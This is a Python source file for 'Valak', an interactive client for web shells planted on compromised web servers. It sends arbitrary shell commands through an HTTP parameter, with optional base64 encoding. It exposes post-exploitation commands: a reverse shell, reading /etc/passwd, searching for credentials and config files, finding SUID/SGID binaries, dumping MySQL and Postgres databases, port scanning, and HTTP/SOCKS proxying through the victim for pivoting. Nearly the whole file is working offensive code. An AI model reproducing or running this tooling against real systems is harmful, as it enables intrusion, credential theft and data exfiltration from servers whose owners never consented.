#!/usr/bin/env python3
"""
Valak - A robust interactive client for web-based shell interfaces.

Features:
- Multiple encoding strategies (URL, Base64, Raw)
- GET and POST HTTP methods
- Request timeouts and automatic retries
- SSL verification control
- Custom headers and authentication
- Command history with readline
- Non-interactive mode for scripting
- Beautiful colored output with Rich
- Interactive SQL console mode
- Session save/load functionality
- Tab completion for commands and modules
- Multi-target management
- File editing with local editor
- HTTP/SOCKS proxy server mode
"""

import argparse
import base64
import json
import logging
import os
import sys
from typing import Optional
from urllib.parse import quote_plus

try:
    import readline

    READLINE_AVAILABLE = True
except ImportError:
    READLINE_AVAILABLE = False

import requests
from requests.adapters import HTTPAdapter
from rich import box
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from rich.table import Table
from rich.text import Text
from rich.theme import Theme
from urllib3.util.retry import Retry

# Custom theme for the application
customTheme = Theme(
    {
        "info": "cyan",
        "warning": "yellow",
        "error": "bold red",
        "success": "bold green",
        "prompt": "bold magenta",
        "command": "bold blue",
        "output": "white",
        "banner": "bold cyan",
    }
)

console = Console(theme=customTheme)


class ValakClient:
    """A robust client for interacting with remote web shells."""

    def __init__(
        self,
        endpoint: str,
        method: str = "GET",
        paramName: str = "0",
        encoding: str = "url",
        timeout: int = 30,
        verifySsl: bool = True,
        maxRetries: int = 3,
        auth: Optional[tuple] = None,
        headers: Optional[dict] = None,
        proxy: Optional[str] = None,
        logFile: Optional[str] = None,
    ):
        """
        Initialize the Valak shell client.

        Args:
            endpoint: Target webshell URL
            method: HTTP method (GET or POST)
            paramName: Parameter name for commands
            encoding: Command encoding (url, base64, raw)
            timeout: Request timeout in seconds
            verifySsl: Whether to verify SSL certificates
            maxRetries: Maximum number of retry attempts
            auth: Optional tuple of (username, password) for HTTP auth
            headers: Optional custom headers dict
            proxy: Optional proxy URL
            logFile: Optional path to log file for command/output logging
        """
        self.endpoint = endpoint
        self.method = method.upper()
        self.paramName = paramName
        self.encoding = encoding.lower()
        self.timeout = timeout
        self.verifySsl = verifySsl
        self.auth = auth
        self.customHeaders = headers or {}
        self.logFile = logFile

        # Setup logging
        self.logger = logging.getLogger(__name__)

        # Validate inputs
        if self.method not in ["GET", "POST"]:
            raise ValueError(f"Invalid method: {self.method}. Must be GET or POST.")

        if self.encoding not in ["url", "base64", "raw"]:
            raise ValueError(f"Invalid encoding: {self.encoding}. Must be url, base64, or raw.")

        if not self.endpoint.startswith(("http://", "https://")):
            raise ValueError(
                f"Invalid endpoint: {self.endpoint}. Must start with http:// or https://"
            )

        # Setup session with retries
        self.session = requests.Session()
        retryStrategy = Retry(
            total=maxRetries,
            backoff_factor=0.5,
            status_forcelist=[429, 500, 502, 503, 504],
            allowed_methods=["GET", "POST", "HEAD"],
        )
        adapter = HTTPAdapter(max_retries=retryStrategy)
        self.session.mount("http://", adapter)
        self.session.mount("https://", adapter)

        # Set authentication if provided
        if self.auth:
            self.session.auth = self.auth

        # Set custom headers
        self.session.headers.update(self.customHeaders)

        # Configure proxy if provided
        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

        # Initialize modules
        try:
            from modules import (
                AuditModule,
                FileModule,
                NetworkModule,
                SQLModule,
                SystemModule,
            )

            self.file = FileModule(self)
            self.sql = SQLModule(self)
            self.network = NetworkModule(self)
            self.audit = AuditModule(self)
            self.system = SystemModule(self)
            self.modules_loaded = True
        except ImportError as e:
            self.logger.warning(f"Failed to load modules: {e}")
            self.modules_loaded = False

        # Initialize new features
        self.command_history: list = []
        self.session_manager = None
        self.sql_console = None
        self.file_editor = None
        self.proxy_server = None
        self.target_manager = None
        self.tab_completer = None

        self.logger.info(f"Valak client initialized: {self.endpoint}")

    def encodeCommand(self, command: str) -> str:
        """Encode command based on selected encoding strategy."""
        if self.encoding == "url":
            return quote_plus(command)
        elif self.encoding == "base64":
            return base64.b64encode(command.encode()).decode()
        else:  # raw
            return command

    def executeCommand(self, command: str) -> str:
        """
        Execute a command on the Valak shell.

        Args:
            command: The command to execute

        Returns:
            The response text from the server

        Raises:
            requests.RequestException: On network errors
        """
        encodedCmd = self.encodeCommand(command)

        try:
            if self.method == "GET":
                url = f"{self.endpoint}?{self.paramName}={encodedCmd}"
                self.logger.debug(f"GET request to: {url}")
                response = self.session.get(url, timeout=self.timeout, verify=self.verifySsl)
            else:  # POST
                data = {self.paramName: encodedCmd}
                self.logger.debug(f"POST request to: {self.endpoint} with data: {data}")
                response = self.session.post(
                    self.endpoint, data=data, timeout=self.timeout, verify=self.verifySsl
                )

            response.raise_for_status()

            # Handle response encoding safely
            try:
                return response.text
            except UnicodeDecodeError:
                self.logger.warning("Response contains non-UTF8 data, using latin-1 fallback")
                return response.content.decode("latin-1", errors="replace")

        except requests.Timeout:
            self.logger.error(f"Request timed out after {self.timeout} seconds")
            raise
        except requests.ConnectionError as e:
            self.logger.error(f"Connection error: {e}")
            raise
        except requests.HTTPError as e:
            statusCode = e.response.status_code if e.response else "unknown"
            self.logger.error(f"HTTP error {statusCode}: {e}")
            raise
        except requests.RequestException as e:
            self.logger.error(f"Request failed: {e}")
            raise

    def checkConnection(self) -> bool:
        """Test webshell connectivity by sending a safe probe command.

        Returns True when the endpoint responds with HTTP 200 to a test command.
        """
        try:
            # Send a harmless echo command as a probe
            response = self.executeCommand("echo 1")
            # If we get any response without exception, connection is established
            return True
        except requests.RequestException:
            return False

    def logToFile(self, command: str, output: str):
        """Write command and output to log file if logging is enabled."""
        if not self.logFile:
            return

        try:
            from datetime import datetime

            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(self.logFile, "a", encoding="utf-8") as f:
                f.write(f"\n{'='*80}\n")
                f.write(f"[{timestamp}] Command: {command}\n")
                f.write(f"{'-'*80}\n")
                f.write(output)
                f.write(f"\n{'='*80}\n")
        except Exception as e:
            self.logger.warning(f"Failed to write to log file: {e}")

    def handleModuleCommand(self, command: str) -> str:
        """Handle module commands (commands starting with :).

        Args:
            command: Command without the leading ':'

        Returns:
            Command output or help message
        """
        if not self.modules_loaded:
            return "Modules not loaded. Please check installation."

        parts = command.split()
        if not parts:
            return ""

        cmd = parts[0].lower()
        args = parts[1:] if len(parts) > 1 else []

        # Help command
        if cmd == "help":
            return self.getModuleHelp()

        # File operations
        if cmd == "upload":
            if len(args) < 2:
                return "Usage: :upload <local_path> <remote_path>"
            success = self.file.upload(args[0], args[1])
            return f"Upload {'successful' if success else 'failed'}"

        elif cmd == "download":
            if len(args) < 2:
                return "Usage: :download <remote_path> <local_path>"
            success = self.file.download(args[0], args[1])
            return f"Download {'successful' if success else 'failed'}"

        elif cmd in ["ls", "list"]:
            path = args[0] if args else "."
            detailed = "--detail" in args or "-l" in args
            return self.file.ls(path, detailed)

        elif cmd == "find":
            if not args:
                return "Usage: :find <path> [--name pattern] [--type f|d|l]"
            path = args[0]
            name = args[args.index("--name") + 1] if "--name" in args else ""
            ftype = args[args.index("--type") + 1] if "--type" in args else ""
            return self.file.find(path, name, ftype)

        elif cmd == "grep":
            if len(args) < 2:
                return "Usage: :grep <pattern> <files> [options]"
            return self.file.grep(args[0], args[1], " ".join(args[2:]))

        elif cmd == "cat":
            if not args:
                return "Usage: :cat <file_path>"
            return self.file.cat(args[0])

        elif cmd == "rm":
            if not args:
                return "Usage: :rm <path> [--recursive]"
            return self.file.rm(args[0], "--recursive" in args or "-r" in args)

        elif cmd == "cp":
            if len(args) < 2:
                return "Usage: :cp <source> <dest> [--recursive]"
            return self.file.cp(args[0], args[1], "--recursive" in args or "-r" in args)

        elif cmd == "chmod":
            if len(args) < 2:
                return "Usage: :chmod <mode> <path>"
            return self.file.chmod(args[1], args[0])

        elif cmd == "mkdir":
            if not args:
                return "Usage: :mkdir <path> [--parents]"
            return self.file.mkdir(args[0], "--parents" in args or "-p" in args)

        # SQL operations
        elif cmd == "sql":
            if len(args) < 2:
                return "Usage: :sql <mysql|postgres|sqlite> <query> [--host HOST] [--user USER] [--password PASS] [--database DB]"
            dbtype = args[0].lower()
            query = args[1]

            # Parse optional parameters
            host = args[args.index("--host") + 1] if "--host" in args else "localhost"
            user = args[args.index("--user") + 1] if "--user" in args else "root"
            password = args[args.index("--password") + 1] if "--password" in args else ""
            database = args[args.index("--database") + 1] if "--database" in args else ""

            if dbtype == "mysql":
                return self.sql.mysql_query(query, host, user, password, database)
            elif dbtype == "postgres":
                return self.sql.postgres_query(query, host, user, password, database)
            elif dbtype == "sqlite":
                if not database:
                    return "SQLite requires --database parameter with file path"
                return self.sql.sqlite_query(query, database)
            else:
                return f"Unknown database type: {dbtype}"

        elif cmd == "sqldump":
            if not args:
                return "Usage: :sqldump <mysql|postgres> [--host HOST] [--user USER] [--password PASS] [--database DB] [--output FILE]"
            dbtype = args[0].lower()
            host = args[args.index("--host") + 1] if "--host" in args else "localhost"
            user = args[args.index("--user") + 1] if "--user" in args else "root"
            password = args[args.index("--password") + 1] if "--password" in args else ""
            database = args[args.index("--database") + 1] if "--database" in args else ""
            output = args[args.index("--output") + 1] if "--output" in args else None

            if dbtype == "mysql":
                return self.sql.mysql_dump(host, user, password, database, output)
            elif dbtype == "postgres":
                return self.sql.postgres_dump(host, user, database, output)
            else:
                return f"Unknown database type: {dbtype}"

        # Network operations
        elif cmd == "portscan":
            if not args:
                return "Usage: :portscan <target> [--start PORT] [--end PORT]"
            target = args[0]
            start = int(args[args.index("--start") + 1]) if "--start" in args else 1
            end = int(args[args.index("--end") + 1]) if "--end" in args else 1024
            ports = self.network.port_scan(target, start, end)
            return (
                f"Open ports on {target}: {', '.join(map(str, ports)) if ports else 'none found'}"
            )

        elif cmd == "ifconfig":
            return self.network.ifconfig()

        elif cmd == "curl":
            if not args:
                return "Usage: :curl <url> [--method GET|POST] [--data DATA]"
            url = args[0]
            method = args[args.index("--method") + 1] if "--method" in args else "GET"
            data = args[args.index("--data") + 1] if "--data" in args else None
            return self.network.curl(url, method, data)

        elif cmd == "revshell":
            if len(args) < 2:
                return "Usage: :revshell <host> <port>"
            return self.network.reverse_shell(args[0], int(args[1]))

        elif cmd == "netstat":
            return self.network.netstat()

        # Audit operations
        elif cmd == "findsuid":
            path = args[0] if args else "/"
            return self.audit.find_suid(path)

        elif cmd == "findsgid":
            path = args[0] if args else "/"
            return self.audit.find_sgid(path)

        elif cmd == "phpinfo":
            return self.audit.php_info()

        elif cmd == "passwd":
            return self.audit.read_etc_passwd()

        elif cmd == "findconfig":
            path = args[0] if args else "."
            return self.audit.find_config_files(path)

        elif cmd == "findcreds":
            path = args[0] if args else "."
            return self.audit.find_credentials(path)

        # System operations
        elif cmd == "sysinfo":
            info = self.system.info()
            output = []
            for key, value in info.items():
                output.append(f"{key}: {value}")
            return "\n".join(output)

        elif cmd == "ps":
            detailed = "--detail" in args
            return self.system.processes(detailed)

        elif cmd == "env":
            return self.system.env_vars()

        elif cmd == "services":
            return self.system.list_services()

        else:
            return f"Unknown module command: {cmd}. Type ':help' for available commands."

    def getModuleHelp(self) -> str:
        """Get help text for all module commands."""
        help_text = """
[bold cyan]Available Module Commands:[/bold cyan]

[bold yellow]File Operations:[/bold yellow]
  :upload <local> <remote>     - Upload file to target
  :download <remote> <local>   - Download file from target
  :ls [path] [-l]              - List directory contents
  :find <path> [--name] [--type] - Find files
  :grep <pattern> <files>      - Search in files
  :cat <file>                  - Read file
  :rm <path> [-r]              - Remove file/directory
  :cp <src> <dest> [-r]        - Copy file/directory
  :chmod <mode> <path>         - Change permissions
  :mkdir <path> [-p]           - Create directory

[bold yellow]SQL Operations:[/bold yellow]
  :sql <mysql|postgres|sqlite> <query> [options]
  :sqldump <mysql|postgres> [options]

[bold yellow]Network Operations:[/bold yellow]
  :portscan <target> [--start] [--end]
  :ifconfig                    - Network interfaces
  :curl <url> [options]        - HTTP request
  :revshell <host> <port>      - Reverse shell
  :netstat                     - Network connections

[bold yellow]Security Audit:[/bold yellow]
  :findsuid [path]             - Find SUID files
  :findsgid [path]             - Find SGID files
  :phpinfo                     - PHP configuration
  :passwd                      - Read /etc/passwd
  :findconfig [path]           - Find config files
  :findcreds [path]            - Search for credentials

[bold yellow]System Operations:[/bold yellow]
  :sysinfo                     - System information
  :ps [--detail]               - Running processes
  :env                         - Environment variables
  :services                    - List services

[bold green]Advanced Features:[/bold green]
  session save <name>          - Save current session
  session load <name>          - Load saved session
  session list                 - List all sessions
  session delete <name>        - Delete a session
  
  sql-console <type> <conn>    - Interactive SQL console
                                 Example: sql-console mysql user:pass@localhost/db
  
  edit <remote_file> [editor]  - Edit remote file with local editor
  
  proxy start [http|socks] [host:port] - Start proxy server
  proxy stop                   - Stop proxy server
  
  target add <name> <endpoint> - Add target to multi-target mode
  target remove <name>         - Remove target
  target list                  - List all targets
  target switch <name>         - Switch active target
"""
        return help_text

    def runInteractive(self):
        """Run the shell in interactive mode with Rich formatting."""
        # Display banner
        banner = Panel.fit(
            "[banner]Valak Shell - Interactive Web Shell Client[/banner]",
            border_style="cyan",
            box=box.DOUBLE,
        )
        console.print(banner)

        # Display connection info
        infoTable = Table(show_header=False, box=box.SIMPLE, padding=(0, 1))
        infoTable.add_column(style="bold cyan")
        infoTable.add_column(style="white")

        infoTable.add_row("[Target]:\t\t", self.endpoint)
        infoTable.add_row("[Method]:\t\t", self.method)
        infoTable.add_row("[Encoding]:\t\t", self.encoding)
        infoTable.add_row("[Timeout]:\t\t", f"{self.timeout}s")
        infoTable.add_row("[OK] SSL Verify:\t\t", "Yes" if self.verifySsl else "No")
        if self.logFile:
            infoTable.add_row("[Log File]:\t\t", self.logFile)

        console.print(infoTable)
        console.print()
        # One-time connection check: if endpoint responds 200, show a simple info line
        try:
            if self.checkConnection():
                console.print(f"[info]  [+] Connection Established to {self.endpoint}[/info]")
                console.print()
        except Exception:
            # Don't fail interactive startup on connection check errors
            pass

        console.print("[info][*] Type 'exit' or 'quit' to close, Ctrl+C to interrupt[/info]")
        if self.modules_loaded:
            console.print("[info][*] Type ':help' to see available modules and commands[/info]")
        console.print()

        # Enable tab completion if available
        if READLINE_AVAILABLE:
            try:
                from lib.completer import ShellCompleter

                self.tab_completer = ShellCompleter()
                self.tab_completer.enable()
                console.print("[dim][*] Tab completion enabled[/dim]")
            except ImportError:
                pass

        # working-directory printing removed (feature disabled)

        try:
            while True:
                try:
                    # Static prompt (working-directory printing removed)
                    # Print styled prompt, then use raw input to prevent backspace from erasing prompt
                    console.print("[prompt][remote] $[/prompt] ", end="")
                    sys.stdout.flush()
                    command = sys.stdin.readline()
                    if command:
                        command = command.strip()
                    else:
                        # EOF received
                        console.print()
                        break

                    if not command:
                        continue

                    if command.lower() in ["exit", "quit"]:
                        console.print("[info][*] Exiting...[/info]")
                        break

                    # Track command history
                    self.command_history.append(command)

                    # Handle special commands
                    if command.startswith("session "):
                        self._handle_session_command(command[8:])
                        console.print()
                        continue

                    if command.startswith("sql-console"):
                        self._handle_sql_console_command(command)
                        console.print()
                        continue

                    if command.startswith("edit "):
                        self._handle_edit_command(command[5:])
                        console.print()
                        continue

                    if command.startswith("proxy "):
                        self._handle_proxy_command(command[6:])
                        console.print()
                        continue

                    if command.startswith("target "):
                        self._handle_target_command(command[7:])
                        console.print()
                        continue

                    # Handle module commands (starting with :)
                    if command.startswith(":"):
                        response = self.handleModuleCommand(command[1:])
                        if response:
                            # Use Text with no_wrap and emoji=False to prevent emoji conversion
                            outputText = Text(response.rstrip(), no_wrap=False)
                            outputPanel = Panel(
                                outputText,
                                title="[command]Module Output[/command]",
                                title_align="left",
                                border_style="green",
                                box=box.ROUNDED,
                            )
                            console.print(outputPanel, emoji=False)
                        console.print()
                        continue

                    # Execute command with spinner
                    with Progress(
                        SpinnerColumn(),
                        TextColumn("[progress.description]{task.description}"),
                        console=console,
                        transient=True,
                    ) as progress:
                        progress.add_task(description="Executing command...", total=None)
                        response = (
                            self.executeCommand(command)
                            .replace("<pre>", "")
                            .replace("</pre>", "")
                            .strip()
                        )

                    # Log to file if enabled
                    self.logToFile(command, response)

                    # Print response in a panel
                    if response:
                        # Use Text with no_wrap and emoji=False to prevent emoji conversion
                        outputText = Text(response.rstrip(), no_wrap=False)
                        outputPanel = Panel(
                            outputText,
                            title="[command]Output[/command]",
                            title_align="left",
                            border_style="blue",
                            box=box.ROUNDED,
                        )
                        console.print(outputPanel, emoji=False)
                    else:
                        console.print("[warning][WARN]  No output returned[/warning]")

                    console.print()

                except KeyboardInterrupt:
                    console.print(
                        "\n[warning][WARN]  Interrupted. Type 'exit' to quit or continue.[/warning]"
                    )
                    continue
                except requests.RequestException as e:
                    console.print(f"[error][!] Request failed: {e}[/error]")
                    console.print(
                        "[info]Connection issue. Type 'exit' to quit or try again.[/info]"
                    )
                    continue
                except Exception as e:
                    console.print(f"[error][!] Error: {e}[/error]")
                    continue

        except (EOFError, KeyboardInterrupt):
            console.print("\n[info]Session terminated.[/info]")

    def runCommand(self, command: str) -> int:
        """
        Run a single command non-interactively.

        Args:
            command: The command to execute

        Returns:
            Exit code (0 for success, 1 for failure)
        """
        try:
            with Progress(
                SpinnerColumn(),
                TextColumn("[progress.description]{task.description}"),
                console=console,
                transient=True,
            ) as progress:
                progress.add_task(description=f"Executing: {command}", total=None)
                response = (
                    self.executeCommand(command).replace("<pre>", "").replace("</pre>", "").strip()
                )

            # Print to stdout without Rich formatting for piping
            sys.stdout.write(response if response.endswith("\n") else response + "\n")
            return 0
        except Exception as e:
            console.print(f"[error][!] Error: {e}[/error]")
            return 1

    def _handle_session_command(self, args: str) -> None:
        """Handle session save/load commands."""
        from lib.session import SessionManager

        if not self.session_manager:
            self.session_manager = SessionManager()

        parts = args.split(maxsplit=1)
        if not parts:
            console.print("[yellow][!] Usage: session <save|load|list|delete> [name][/yellow]")
            return

        action = parts[0]

        if action == "save":
            if len(parts) < 2:
                console.print("[yellow][!] Usage: session save <name>[/yellow]")
                return
            name = parts[1]
            try:
                path = self.session_manager.save_session(
                    name=name,
                    endpoint=self.endpoint,
                    method=self.method,
                    param_name=self.paramName,
                    encoding=self.encoding,
                    timeout=self.timeout,
                    verify_ssl=self.verifySsl,
                    headers=self.customHeaders,
                    command_history=self.command_history,
                )
                console.print(f"[green][+] Session saved: {path}[/green]")
            except Exception as e:
                console.print(f"[red][!] Failed to save session: {e}[/red]")

        elif action == "load":
            if len(parts) < 2:
                console.print("[yellow][!] Usage: session load <name>[/yellow]")
                return
            name = parts[1]
            try:
                data = self.session_manager.load_session(name)
                console.print(f"[green][+] Loaded session: {data['name']}[/green]")
                console.print(f"[cyan]Endpoint: {data['endpoint']}[/cyan]")
                console.print(f"[cyan]Commands in history: {len(data.get('command_history', []))}[/cyan]")
            except FileNotFoundError:
                console.print(f"[red][!] Session not found: {name}[/red]")
            except Exception as e:
                console.print(f"[red][!] Failed to load session: {e}[/red]")

        elif action == "list":
            sessions = self.session_manager.list_sessions()
            if not sessions:
                console.print("[yellow][!] No saved sessions[/yellow]")
                return

            table = Table(title="Saved Sessions", box=box.SIMPLE)
            table.add_column("Name", style="cyan")
            table.add_column("Endpoint", style="white")
            table.add_column("Created", style="dim")

            for session in sessions:
                table.add_row(session["name"], session["endpoint"], session["created"])

            console.print(table)

        elif action == "delete":
            if len(parts) < 2:
                console.print("[yellow][!] Usage: session delete <name>[/yellow]")
                return
            name = parts[1]
            if self.session_manager.delete_session(name):
                console.print(f"[green][+] Session deleted: {name}[/green]")
            else:
                console.print(f"[red][!] Session not found: {name}[/red]")

        else:
            console.print(f"[yellow][!] Unknown action: {action}[/yellow]")

    def _handle_sql_console_command(self, args: str) -> None:
        """Handle SQL console commands."""
        from lib.sql_console import SQLConsole

        if not self.sql_console:
            self.sql_console = SQLConsole(self.executeCommand)

        parts = args.split(maxsplit=2)
        if len(parts) < 2:
            console.print("[yellow][!] Usage: sql-console <mysql|postgres|sqlite> <connection_string>[/yellow]")
            console.print("[cyan]Example: sql-console mysql user:pass@localhost/dbname[/cyan]")
            return

        _, db_type = parts[0], parts[1]

        # Parse connection string
        if "@" in db_type:
            # Format: user:pass@host/database
            auth_host, database = db_type.split("/", 1) if "/" in db_type else (db_type, "")
            auth, host = auth_host.split("@", 1) if "@" in auth_host else ("", auth_host)
            user, password = auth.split(":", 1) if ":" in auth else (auth, "")

            if self.sql_console.connect(parts[1] if len(parts) > 1 else "mysql", host, user, password, database):
                self.sql_console.run()
        else:
            console.print("[yellow][!] Invalid connection string format[/yellow]")

    def _handle_edit_command(self, args: str) -> None:
        """Handle file edit commands."""
        from lib.file_editor import FileEditor

        if not self.file_editor:
            if not self.modules_loaded:
                console.print("[red][!] Modules not loaded[/red]")
                return

            def download_wrapper(remote, local):
                return self.file.download(remote, local)

            def upload_wrapper(local, remote):
                return self.file.upload(local, remote)

            self.file_editor = FileEditor(download_wrapper, upload_wrapper)

        parts = args.split(maxsplit=1)
        if not parts:
            console.print("[yellow][!] Usage: edit <remote_file> [editor][/yellow]")
            return

        remote_path = parts[0]
        editor = parts[1] if len(parts) > 1 else None

        self.file_editor.edit_file(remote_path, editor=editor)

    def _handle_proxy_command(self, args: str) -> None:
        """Handle proxy server commands."""
        from lib.proxy_server import HTTPProxyServer, SOCKSProxyServer

        parts = args.split()
        if not parts:
            console.print("[yellow][!] Usage: proxy <start|stop> [http|socks] [host:port][/yellow]")
            return

        action = parts[0]

        if action == "start":
            proxy_type = parts[1] if len(parts) > 1 else "http"
            host_port = parts[2] if len(parts) > 2 else "127.0.0.1:8080"

            try:
                host, port = host_port.split(":")
                port = int(port)
            except ValueError:
                console.print("[red][!] Invalid host:port format[/red]")
                return

            if proxy_type == "http":
                self.proxy_server = HTTPProxyServer(self.executeCommand, host, port)
                self.proxy_server.start()
            elif proxy_type == "socks":
                self.proxy_server = SOCKSProxyServer(self.executeCommand, host, port)
                self.proxy_server.start()
            else:
                console.print(f"[red][!] Unknown proxy type: {proxy_type}[/red]")

        elif action == "stop":
            if self.proxy_server:
                self.proxy_server.stop()
                self.proxy_server = None
            else:
                console.print("[yellow][!] No proxy server running[/yellow]")

        else:
            console.print(f"[yellow][!] Unknown action: {action}[/yellow]")

    def _handle_target_command(self, args: str) -> None:
        """Handle multi-target commands."""
        from lib.target_manager import TargetManager

        if not self.target_manager:
            self.target_manager = TargetManager()

        parts = args.split()
        if not parts:
            console.print("[yellow][!] Usage: target <add|remove|list|switch> [args][/yellow]")
            return

        action = parts[0]

        if action == "add":
            if len(parts) < 3:
                console.print("[yellow][!] Usage: target add <name> <endpoint>[/yellow]")
                return
            self.target_manager.add_target(parts[1], parts[2])

        elif action == "remove":
            if len(parts) < 2:
                console.print("[yellow][!] Usage: target remove <name>[/yellow]")
                return
            self.target_manager.remove_target(parts[1])

        elif action == "list":
            self.target_manager.list_targets()

        elif action == "switch":
            if len(parts) < 2:
                console.print("[yellow][!] Usage: target switch <name>[/yellow]")
                return
            self.target_manager.switch_target(parts[1])

        else:
            console.print(f"[yellow][!] Unknown action: {action}[/yellow]")

    def runScript(self, scriptPath: str) -> int:
        """
        Run commands from a file.

        Args:
            scriptPath: Path to file containing commands (one per line)

        Returns:
            Exit code (0 for success, 1 for any failure)
        """
        try:
            with open(scriptPath, "r", encoding="utf-8") as f:
                commands = [line.strip() for line in f if line.strip() and not line.startswith("#")]

            console.print(f"[info]📜 Executing {len(commands)} commands from {scriptPath}[/info]")
            errors = 0

            with Progress(console=console) as progress:
                task = progress.add_task("[cyan]Running commands...", total=len(commands))

                for i, command in enumerate(commands, 1):
                    console.print(f"\n[command][{i}/{len(commands)}] {command}[/command]")
                    try:
                        response = (
                            self.executeCommand(command)
                            .replace("<pre>", "")
                            .replace("</pre>", "")
                            .strip()
                        )

                        outputPanel = Panel(
                            response.rstrip() if response else "[dim]No output[/dim]",
                            title=f"Output #{i}",
                            border_style="green",
                            box=box.SIMPLE,
                        )
                        console.print(outputPanel)
                    except Exception as e:
                        console.print(f"[error][!] Command failed: {e}[/error]")
                        errors += 1

                    progress.update(task, advance=1)

            # Summary
            successCount = len(commands) - errors
            summaryTable = Table(show_header=False, box=box.SIMPLE)
            summaryTable.add_column(style="bold")
            summaryTable.add_column(style="white")

            summaryTable.add_row("[OK] Succeeded:", f"[success]{successCount}[/success]")
            summaryTable.add_row(
                "[!] Failed:", f"[error]{errors}[/error]" if errors > 0 else "[dim]0[/dim]"
            )
            summaryTable.add_row("📊 Total:", str(len(commands)))

            console.print("\n", summaryTable)
            return 1 if errors > 0 else 0

        except FileNotFoundError:
            console.print(f"[error][!] Script file not found: {scriptPath}[/error]")
            return 1
        except Exception as e:
            console.print(f"[error][!] Error reading script: {e}[/error]")
            return 1


def setupReadline(historyFile: Optional[str] = None):
    """Setup readline for command history and tab completion."""
    if not READLINE_AVAILABLE:
        return

    # Set history file
    if historyFile is None:
        historyFile = os.path.expanduser("~/.valak_history")

    # Load history
    if os.path.exists(historyFile):
        try:
            readline.read_history_file(historyFile)  # type: ignore
        except Exception:
            pass

    # Save history on exit
    import atexit

    atexit.register(lambda: readline.write_history_file(historyFile))  # type: ignore

    # Configure readline
    readline.set_history_length(1000)  # type: ignore


def parseHeaders(headerStrings: list) -> dict:
    """Parse header strings in format 'Key: Value' into a dict."""
    headers = {}
    for header in headerStrings:
        if ":" not in header:
            raise ValueError(f"Invalid header format: {header}. Expected 'Key: Value'")
        key, value = header.split(":", 1)
        headers[key.strip()] = value.strip()
    return headers


def main():
    """Main entry point."""
    parser = argparse.ArgumentParser(
        description="Valak - Robust interactive client for web-based shells",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic interactive session
  %(prog)s https://target.com/shell.php

  # Use POST with base64 encoding
  %(prog)s https://target.com/shell.php --method POST --encoding base64

  # Run a single command
  %(prog)s https://target.com/shell.php --command "whoami"

  # Execute commands from a file
  %(prog)s https://target.com/shell.php --script commands.txt

  # With custom headers and authentication
  %(prog)s https://target.com/shell.php -H "User-Agent: CustomAgent" --auth user:pass

  # Disable SSL verification (use with caution!)
  %(prog)s https://target.com/shell.php --no-verify
        """,
    )

    # Required arguments
    parser.add_argument("endpoint", help="Target webshell URL (e.g., https://target.com/shell.php)")

    # HTTP configuration
    parser.add_argument(
        "-m",
        "--method",
        choices=["GET", "POST"],
        default="GET",
        help="HTTP method to use (default: GET)",
    )

    parser.add_argument(
        "-p", "--param", default="0", help="Parameter name for commands (default: 0)"
    )

    parser.add_argument(
        "-e",
        "--encoding",
        choices=["url", "base64", "raw"],
        default="url",
        help="Command encoding strategy (default: url)",
    )

    parser.add_argument(
        "-t", "--timeout", type=int, default=30, help="Request timeout in seconds (default: 30)"
    )

    parser.add_argument(
        "--no-verify", action="store_true", help="Disable SSL certificate verification (insecure!)"
    )

    # working-directory printing removed; previous --no-pwd option deprecated

    parser.add_argument(
        "-r", "--retries", type=int, default=3, help="Maximum number of retry attempts (default: 3)"
    )

    # Authentication and headers
    parser.add_argument(
        "-a",
        "--auth",
        metavar="USER:PASS",
        help="HTTP Basic authentication (format: username:password)",
    )

    parser.add_argument(
        "-H",
        "--header",
        action="append",
        dest="headers",
        metavar="HEADER",
        help="Custom header (format: 'Key: Value'). Can be used multiple times.",
    )

    parser.add_argument("--proxy", help="Proxy URL (e.g., http://127.0.0.1:8080)")

    # Execution modes
    parser.add_argument(
        "-c", "--command", help="Execute a single command and exit (non-interactive)"
    )

    parser.add_argument(
        "-s", "--script", help="Execute commands from a file (one command per line)"
    )

    # Logging
    parser.add_argument("-v", "--verbose", action="store_true", help="Enable verbose logging")

    parser.add_argument(
        "-q", "--quiet", action="store_true", help="Suppress informational messages"
    )

    parser.add_argument(
        "-l", "--log", metavar="FILE", help="Log all commands and outputs to a file"
    )

    args = parser.parse_args()

    # Configure logging
    if args.verbose:
        logging.basicConfig(level=logging.DEBUG, format="[%(levelname)s] %(message)s")
    elif args.quiet:
        logging.basicConfig(level=logging.ERROR, format="[%(levelname)s] %(message)s")
    else:
        logging.basicConfig(level=logging.INFO, format="[%(levelname)s] %(message)s")

    # Parse authentication
    auth = None
    if args.auth:
        if ":" not in args.auth:
            console.print(
                "[error][!] Error: Authentication must be in format 'username:password'[/error]"
            )
            return 1
        username, password = args.auth.split(":", 1)
        auth = (username, password)

    # Parse custom headers
    headers = {}
    if args.headers:
        try:
            headers = parseHeaders(args.headers)
        except ValueError as e:
            console.print(f"[error][!] Error: {e}[/error]")
            return 1

    # Create client
    try:
        client = ValakClient(
            endpoint=args.endpoint,
            method=args.method,
            paramName=args.param,
            encoding=args.encoding,
            timeout=args.timeout,
            verifySsl=not args.no_verify,
            maxRetries=args.retries,
            auth=auth,
            headers=headers,
            proxy=args.proxy,
            logFile=args.log,
        )
    except ValueError as e:
        console.print(f"[error][!] Error: {e}[/error]")
        return 1

    # Disable SSL warnings if verification is disabled
    if args.no_verify:
        import urllib3

        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        console.print("[warning][WARN]  SSL verification disabled![/warning]")

    # Execute based on mode
    try:
        if args.command:
            # Single command mode
            return client.runCommand(args.command)
        elif args.script:
            # Script mode
            return client.runScript(args.script)
        else:
            # Interactive mode
            setupReadline()
            client.runInteractive()
            return 0
    except KeyboardInterrupt:
        console.print("\n[info][WARN]  Interrupted by user.[/info]")
        return 130
    except Exception as e:
        console.print(f"[error][!] Fatal error: {e}[/error]")
        if args.verbose:
            import traceback

            console.print("[error]" + traceback.format_exc() + "[/error]")
        return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        pass
    except Exception as e:
        console.print(f"[error][!] Unhandled exception: {e}[/error]")
        sys.exit(1)
